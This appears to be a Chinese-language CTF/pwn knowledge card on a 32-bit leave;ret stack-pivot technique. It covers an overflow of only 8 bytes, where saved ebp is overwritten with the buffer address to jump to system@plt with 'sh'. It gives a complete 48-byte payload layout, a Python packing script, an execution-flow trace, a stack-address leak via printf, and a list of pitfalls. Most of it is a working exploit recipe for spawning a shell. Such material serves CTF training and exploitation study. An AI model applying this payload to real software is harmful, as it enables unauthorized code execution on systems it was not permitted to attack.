---
id: i386-leave-ret-stack-pivot-8byte-window
name: i386 8 字节溢出窗口的 leave;ret 栈迁移到缓冲区
description: 32 位 read 只溢出 8 字节时用 leave;ret 栈迁移：saved ebp 覆盖为 buf，ret 覆盖为 leave;ret，二次 leave 把 esp 迁到 buf 后 ret 进 system@plt。
tags: [pwn, harvested]
stage: search
domain: [pwn]
phase: expert
source: harvested
imported_at: 2026-12-04
---

# i386 8 字节溢出窗口的 leave;ret 栈迁移到缓冲区

## 触发信号
- `file` 报 `ELF 32-bit LSB executable, Intel 80386`，无 PIE、无 canary（`nm` 无 `__stack_chk_fail`，函数体无 `fs:0x14` 读取）。
- 漏洞函数形如 `sub esp,0x28; memset(buf,0,0x20); read(0, buf, 0x30); ...; leave; ret`：缓冲区 40 字节，read 长度 48 → **只能覆盖 saved ebp(4B) + ret(4B)，共 8 字节**。
- 团队想直接 `pad + p32(system@plt) + p32(arg)`，发现 8 字节放不下「返回地址 + 假返回 + 参数」三槽，于是反复调偏移或误以为「溢出不够，无解」。
- 二进制里没有现成的 `system("/bin/sh")` 后门（有的话是 `system("echo flag")` 这类诱饵，只回显字样不给 shell）。

## 步骤
1. **先确认溢出窗口到底几个字节**：`buf = ebp-0x28`（40 字节），`read` 长度 `0x30`（48）→ 溢出 8 字节 = saved ebp + ret。**不要脑补第三次 read**；用 `strace -e trace=read,write` 或反汇编逐条数 `call read@plt` 的次数，确认只有两次。
2. **找 leave;ret gadget**：`objdump -d` 里漏洞函数尾部就是（如 `...: c9 leave` / `...: c3 ret`），也可用其它函数尾部的 `leave;ret` 作备选。地址在无 PIE 下固定。
3. **确认 `system@plt` 存在**：`objdump -d -j .plt` 里 `jmp *<GOT>` 且 `objdump -R` 有 `R_386_JUMP_SLOT system`。**不需要 libc 附件、不需要泄漏 libc**——`system@plt` 就在二进制里。
4. **构造 48 字节 payload（buf 内布局 + 8 字节溢出）**：
   ```
   buf+0x00  'aaaa'          # 迁移后第一次 pop ebp 的垃圾
   buf+0x04  p32(system@plt) # 第二次 leave 的 ret 目标
   buf+0x08  'bbbb'          # system 的假返回地址
   buf+0x0c  p32(buf+0x10)   # system 的 arg1 = &"sh"
   buf+0x10  b'sh\0\0'       # 命令串
   buf+0x14  20 字节填充      # 补到 40
   buf+0x28  p32(buf)        # 覆盖 saved ebp = buf
   buf+0x2c  p32(leave;ret)  # 覆盖 ret
   ```
   总长恰为 48 = `read` 长度，一次投递填满。
5. **逐条推演执行流（这是本卡核心，务必自己走一遍）**：
   - `vul` 的 `leave`：`mov esp,ebp`（esp=vul_ebp）→ `pop ebp`（ebp=[vul_ebp]=buf）→ esp=vul_ebp+4；
   - `ret`：eip=[vul_ebp+4]=leave;ret gadget，esp=vul_ebp+8；
   - gadget 的 `leave`：`mov esp,ebp`（**esp=buf**，迁移完成）→ `pop ebp`（ebp='aaaa'）→ esp=buf+4；
   - gadget 的 `ret`：eip=[buf+4]=system@plt，esp=buf+8；
   - 进入 system 时 `[esp]=buf+8`（假返回）、`[esp+4]=buf+0xc`（arg1）→ 即 `system("sh")`。
6. **用 struct.pack 回读自检每个槽位**（无 pwntools 时）：
   ```python
   import struct
   p32=lambda x: struct.pack('<I',x)
   buf=0xffffd000
   pl = b'aaaa'+p32(0x08048400)+b'bbbb'+p32(buf+16)+b'sh\x00\x00'+b'c'*20+p32(buf)+p32(0x080485fd)
   assert len(pl)==48
   assert struct.unpack('<I',pl[0x28:0x2c])[0]==buf
   assert struct.unpack('<I',pl[0x2c:0x30])[0]==0x080485fd
   ```
7. **buf 地址从哪来**：若同一函数里 `printf("Hello, %s\n", buf)` 的格式串是字面量但 `%s` 无 NUL 截断，第一次 read 发满 40 个非 NUL 字节即可越界带出 saved ebp（= 调用者 main 的 ebp M），再按 `buf = M - 0x38` 算（`call vul` 时 esp=M-8，push ret→M-0xc，push ebp→vul_ebp=M-0x10，buf=vul_ebp-0x28=M-0x38）。No PIE 下 gadget/plt 固定，只有 buf 依赖 ASLR。
8. **32 位无 movaps 对齐问题**：`system@plt` 走 i386 cdecl，不需要像 x86_64 那样前置 `ret` 做 16 字节对齐。

## 证据
- 反汇编：`sub esp,0x28`；`memset(ebp-0x28,0,0x20)`；两处 `read(0, ebp-0x28, 0x30)`；尾部 `c9 leave` / `c3 ret`；`.plt` 中 `system@plt` 为 `jmp *GOT`，`objdump -R` 有 `R_386_JUMP_SLOT system`。
- 自检输出：48 字节 payload，`[0x28]=buf`、`[0x2c]=leave;ret`、`[0x04]=system@plt`、`[0x0c]=buf+16`，全部回读一致。
- 执行流推演：两次 `leave` 后 esp 从 vul 栈帧迁到 buf，`ret` 弹出 `system@plt`，此时 `[esp+4]` 正是 `buf+0x10` 的 `"sh"`。

## 坑
- **别把 8 字节当成「无解」**：8 字节刚好够「改 saved ebp + 改 ret」两个槽，栈迁移正是为这种窗口设计的；直接 ROP 链放不下不代表打不通。
- **saved ebp 必须填 buf 本身，不是 buf-4/buf+4**：`leave` 是 `mov esp,ebp; pop ebp`，ebp 指向哪，esp 就迁到哪，随后 `pop` 吃掉 4 字节、`ret` 再吃 4 字节，所以 buf+0 是垃圾槽、buf+4 才是第一个真正的返回地址。
- **假返回地址别省**：`system` 返回后会 `ret` 到 `buf+8`，填 `'bbbb'` 会崩，但 shell 已经起来了；若想干净退出可填 `exit@plt`。
- **`"sh"` 要带 NUL 且不能含 `\n`**：`system` 按 C 字符串取参，`b'sh\x00\x00'` 占 4 字节对齐；若命令串含 `\n` 会被输入路径截断。
- **诱饵后门要静态排除**：`hack()` 里 `push <str>; call system@plt`，读 `.rodata` 确认字符串是 `echo flag` 之类 → 只回显字样，不是 getshell 点，别把 ret 指向它。
- **别去泄漏 libc**：`system@plt` 已在二进制里，无 libc 附件也能打通；把预算花在栈地址泄漏上即可。
